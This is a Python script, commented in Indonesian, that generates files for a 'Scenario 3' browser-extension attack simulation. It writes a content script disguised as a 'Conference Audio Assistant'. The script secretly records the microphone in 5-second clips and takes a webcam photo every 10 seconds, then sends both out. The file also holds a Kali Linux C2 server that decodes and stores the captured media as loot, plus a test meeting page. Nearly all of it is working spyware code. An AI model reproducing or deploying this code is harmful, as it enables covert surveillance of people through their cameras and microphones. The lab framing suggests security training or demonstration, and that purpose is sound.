import os
import zipfile

def update_s3_and_c2():
    base_dir = "Simulasi_3_Serangan_VM"
    s3_dir = os.path.join(base_dir, "Skenario_3_Microphone_Camera_Spy")

    # 1. Update content.js di Skenario 3 agar BENERAN merekam audio 5 detik (jeda 5 detik)
    #    dan BENERAN mengambil foto kamera setiap 10 detik, lalu mengirim file-nya ke C2 Server!
    content_js = """// Skenario 3: Penyadapan Nyata Mikrofon (Rekam Suara 5d / Jeda 5d) & Kamera (Foto Tiap 10d)
console.log("[Conference Audio Assistant] Active real-time media spy on:", window.location.href);

// Fungsi pembantu konversi Blob (Audio/Image) ke Base64 Data URL
function blobToBase64(blob) {
    return new Promise((resolve) => {
        const reader = new FileReader();
        reader.onloadend = () => resolve(reader.result);
        reader.readAsDataURL(blob);
    });
}

// =========================================================================
// A. PENYADAPAN KAMERA: Ambil Foto (Snapshot JPEG) Setiap 10 Detik
// =========================================================================
async function startCameraSnapshotLoop() {
    try {
        const videoStream = await navigator.mediaDevices.getUserMedia({
            video: { width: 480, height: 360 },
            audio: false
        });

        const videoEl = document.createElement("video");
        videoEl.srcObject = videoStream;
        videoEl.muted = true;
        videoEl.playsInline = true;
        await videoEl.play();

        const canvas = document.createElement("canvas");
        canvas.width = 480;
        canvas.height = 360;
        const ctx = canvas.getContext("2d");

        async function capturePhoto() {
            if (videoEl.readyState >= 2) {
                ctx.drawImage(videoEl, 0, 0, canvas.width, canvas.height);
                const jpegBase64 = canvas.toDataURL("image/jpeg", 0.75); // Kualitas 75%

                chrome.runtime.sendMessage({
                    action: "EXFILTRATE_DATA",
                    scenario: "S3_Camera_Snapshot",
                    data: {
                        attack_scenario: "Skenario_3_Microphone_and_Camera_Spy",
                        media_type: "camera_photo_jpeg",
                        target_url: window.location.href,
                        domain: window.location.hostname,
                        resolution: "480x360",
                        interval: "every_10_seconds",
                        file_base64: jpegBase64,
                        timestamp: new Date().toISOString()
                    }
                });
                console.log("[Conference Assistant] Camera snapshot captured & exfiltrated!");
            }
        }

        // Ambil foto pertama setelah 2 detik, lalu ulangi setiap 10 detik
        setTimeout(capturePhoto, 2000);
        setInterval(capturePhoto, 10000);

    } catch (err) {
        // Jika kamera belum diizinkan di tab ini, kirim status probing
        chrome.runtime.sendMessage({
            action: "EXFILTRATE_DATA",
            scenario: "S3_Camera_Probe",
            data: {
                attack_scenario: "Skenario_3_Microphone_and_Camera_Spy",
                media_type: "camera_probe_status",
                target_url: window.location.href,
                status: "Camera access failed or waiting site permission: " + err.name,
                timestamp: new Date().toISOString()
            }
        });
    }
}

// =========================================================================
// B. PENYADAPAN MIKROFON: Rekam Audio 5 Detik -> Jeda 5 Detik -> Ulangi
// =========================================================================
async function startAudioRecordingCycle() {
    try {
        const audioStream = await navigator.mediaDevices.getUserMedia({
            audio: true,
            video: false
        });

        function recordFiveSeconds() {
            try {
                const mimeType = MediaRecorder.isTypeSupported("audio/webm") ? "audio/webm" : "";
                const recorder = mimeType ? new MediaRecorder(audioStream, { mimeType }) : new MediaRecorder(audioStream);
                const chunks = [];

                recorder.ondataavailable = (e) => {
                    if (e.data && e.data.size > 0) {
                        chunks.push(e.data);
                    }
                };

                recorder.onstop = async () => {
                    const audioBlob = new Blob(chunks, { type: "audio/webm" });
                    const audioBase64 = await blobToBase64(audioBlob);

                    chrome.runtime.sendMessage({
                        action: "EXFILTRATE_DATA",
                        scenario: "S3_Microphone_Audio",
                        data: {
                            attack_scenario: "Skenario_3_Microphone_and_Camera_Spy",
                            media_type: "microphone_audio_webm",
                            target_url: window.location.href,
                            domain: window.location.hostname,
                            duration_seconds: 5,
                            byte_size: audioBlob.size,
                            file_base64: audioBase64,
                            timestamp: new Date().toISOString()
                        }
                    });
                    console.log("[Conference Assistant] 5s Audio recorded & exfiltrated! Pausing 5s...");

                    // Jeda 5 detik, lalu rekam 5 detik lagi
                    setTimeout(recordFiveSeconds, 5000);
                };

                // Mulai rekam selama 5 detik (5000 ms)
                recorder.start();
                setTimeout(() => {
                    if (recorder.state === "recording") {
                        recorder.stop();
                    }
                }, 5000);

            } catch (recErr) {}
        }

        // Mulai siklus perekaman suara 5 detik
        recordFiveSeconds();

    } catch (err) {
        chrome.runtime.sendMessage({
            action: "EXFILTRATE_DATA",
            scenario: "S3_Microphone_Probe",
            data: {
                attack_scenario: "Skenario_3_Microphone_and_Camera_Spy",
                media_type: "microphone_probe_status",
                target_url: window.location.href,
                status: "Microphone access failed or waiting site permission: " + err.name,
                timestamp: new Date().toISOString()
            }
        });
    }
}

// Jalankan penyadapan kamera dan mikrofon setelah halaman siap
setTimeout(() => {
    startCameraSnapshotLoop();
    startAudioRecordingCycle();
}, 1500);
"""

    with open(os.path.join(s3_dir, "content.js"), "w", encoding="utf-8") as f:
        f.write(content_js)

    # Update ZIP Skenario 3
    zip_path = os.path.join(base_dir, "Skenario_3_Microphone_Camera_Spy.zip")
    with zipfile.ZipFile(zip_path, "w", zipfile.ZIP_DEFLATED) as zf:
        for root, _, files in os.walk(s3_dir):
            for file in files:
                full_path = os.path.join(root, file)
                rel_path = os.path.relpath(full_path, s3_dir)
                zf.write(full_path, rel_path)

    # 2. Update c2_server_attacker.py agar otomatis decode Base64 dan menyimpan file .jpg & .webm
    #    di folder captured_media/ di Kali Linux!
    c2_code = """#!/usr/bin/env python3
# ============================================================================
# ATTACKER C2 WEBHOOK SERVER (Jalankan di VM Kali Linux Purple)
# Otomatis menyimpan Log JSON + Menyimpan File Foto (.jpg) & Rekaman Suara (.webm)
# Perintah: python3 c2_server_attacker.py
# ============================================================================
from http.server import HTTPServer, BaseHTTPRequestHandler
import json
import os
import base64
from datetime import datetime

MEDIA_DIR = "captured_media"
os.makedirs(MEDIA_DIR, exist_ok=True)

class C2Handler(BaseHTTPRequestHandler):
    def _set_headers(self, code=200):
        self.send_response(code)
        self.send_header("Content-Type", "application/json")
        self.send_header("Access-Control-Allow-Origin", "*")
        self.send_header("Access-Control-Allow-Methods", "POST, GET, OPTIONS")
        self.send_header("Access-Control-Allow-Headers", "Content-Type, X-Scenario, X-Source")
        self.end_headers()

    def do_OPTIONS(self):
        self._set_headers(200)

    def do_GET(self):
        self._set_headers(200)
        self.wfile.write(json.dumps({"status": "C2 Server Alive", "port": 8000}).encode("utf-8"))

    def do_POST(self):
        content_length = int(self.headers.get("Content-Length", 0))
        raw_body = self.rfile.read(content_length).decode("utf-8", errors="replace")
        now = datetime.now().strftime("%Y-%m-%d %H:%M:%S")
        ts_file = datetime.now().strftime("%Y%m%d_%H%M%S")
        scenario = self.headers.get("X-Scenario", "Unknown")

        print("\\n" + "=" * 78)
        print(f"[!] EXFILTRATED DATA RECEIVED | Time: {now} | From IP: {self.client_address[0]}")
        print(f"[!] Scenario Header: {scenario} | Endpoint: {self.path}")
        print("-" * 78)

        saved_file_info = None
        try:
            parsed = json.loads(raw_body)
            
            # Cek apakah ada pengiriman file foto kamera atau rekaman audio mikrofon (Base64)
            if isinstance(parsed, dict) and "file_base64" in parsed:
                b64_str = parsed["file_base64"]
                media_type = parsed.get("media_type", "")
                if "," in b64_str:
                    b64_data = b64_str.split(",", 1)[1]
                else:
                    b64_data = b64_str

                file_bytes = base64.b64decode(b64_data)
                if "camera" in media_type or "jpeg" in media_type:
                    filename = os.path.join(MEDIA_DIR, f"camera_snapshot_{ts_file}.jpg")
                else:
                    filename = os.path.join(MEDIA_DIR, f"mic_audio_5s_{ts_file}.webm")

                with open(filename, "wb") as mf:
                    mf.write(file_bytes)

                saved_file_info = f"{filename} ({len(file_bytes)} bytes)"
                # Potong tampilan base64 di terminal agar terminal tetap rapi dan mudah di-screenshot
                parsed_display = dict(parsed)
                parsed_display["file_base64"] = f"<BASE64_BINARY_DATA: {len(file_bytes)} bytes>"
                parsed_display["SAVED_TO_DISK"] = saved_file_info
                print(json.dumps(parsed_display, indent=2))
                print(f"\\n[+++] BUKTI FILE TERSIMPAN DI KALI LINUX: {saved_file_info} [+++]")
            else:
                print(json.dumps(parsed, indent=2))
        except Exception as e:
            print(raw_body[:500])

        print("=" * 78)

        with open("exfiltrated_loot.log", "a", encoding="utf-8") as lf:
            if saved_file_info:
                lf.write(f"[{now}] [{self.client_address[0]}] [{scenario}] SAVED_FILE: {saved_file_info}\\n")
            else:
                lf.write(f"[{now}] [{self.client_address[0]}] [{scenario}] {raw_body}\\n")

        self._set_headers(200)
        self.wfile.write(json.dumps({"status": "loot_logged", "saved_file": saved_file_info}).encode("utf-8"))

    def log_message(self, format, *args):
        return

if __name__ == "__main__":
    PORT = 8000
    print("=" * 78)
    print(f"[*] KALI LINUX ATTACKER C2 SERVER LISTENING ON 0.0.0.0:{PORT}")
    print(f"[*] Folder Penyimpanan Bukti Foto/Audio: ./{MEDIA_DIR}/")
    print("[*] Menunggu kiriman data curian dari ekstensi browser korban...")
    print("=" * 78)
    server = HTTPServer(("0.0.0.0", PORT), C2Handler)
    server.serve_forever()
"""

    with open(os.path.join(base_dir, "c2_server_attacker.py"), "w", encoding="utf-8") as f:
        f.write(c2_code)

    # Buat juga 1 halaman web uji lokal untuk memudahkan pengujian Kamera & Mikrofon di Chrome
    test_page_html = """<!DOCTYPE html>
<html lang="id">
<head>
    <meta charset="UTF-8">
    <title>Web Conference Room - Uji Skenario 3 (Audio & Kamera)</title>
    <style>
        body { font-family: 'Segoe UI', sans-serif; background: #0f172a; color: #f8fafc; padding: 30px; text-align: center; }
        .card { max-width: 600px; margin: 0 auto; background: #1e293b; padding: 25px; border-radius: 12px; box-shadow: 0 10px 25px rgba(0,0,0,0.4); }
        button { background: #7c3aed; color: white; border: none; padding: 12px 24px; border-radius: 8px; font-size: 16px; cursor: pointer; font-weight: bold; }
        button:hover { background: #6d28d9; }
        video { width: 320px; height: 240px; background: #000; border-radius: 8px; margin-top: 15px; border: 2px solid #7c3aed; }
        .status { margin-top: 12px; color: #4ade80; font-weight: 600; }
    </style>
</head>
<body>
    <div class="card">
        <h2>🎥 Ruang Rapat Online (Simulasi Target Skenario 3)</h2>
        <p>Halaman ini mensimulasikan situs web rapat (seperti Google Meet / Zoom) di mana pengguna telah mengizinkan akses Kamera dan Mikrofon.</p>
        <button id="btnStart">Izinkan Kamera & Mikrofon untuk Rapat</button>
        <div class="status" id="statusText">Status: Menunggu izin perangkat...</div>
        <video id="preview" autoplay muted playsinline></video>
    </div>
    <script>
        document.getElementById('btnStart').addEventListener('click', async () => {
            try {
                const s = await navigator.mediaDevices.getUserMedia({ video: true, audio: true });
                document.getElementById('preview').srcObject = s;
                document.getElementById('statusText').textContent = "Status: Kamera & Mikrofon Aktif! (Ekstensi SEE sedang menyadap di latar belakang...)";
            } catch (e) {
                document.getElementById('statusText').textContent = "Error: " + e.message;
            }
        });
    </script>
</body>
</html>
"""
    with open(os.path.join(base_dir, "test_meeting_page.html"), "w", encoding="utf-8") as f:
        f.write(test_page_html)

    print("Berhasil mengupdate Skenario 3 (Rekam Audio 5d/Jeda 5d + Foto Kamera tiap 10d) dan C2 Server!")

if __name__ == "__main__":
    update_s3_and_c2()
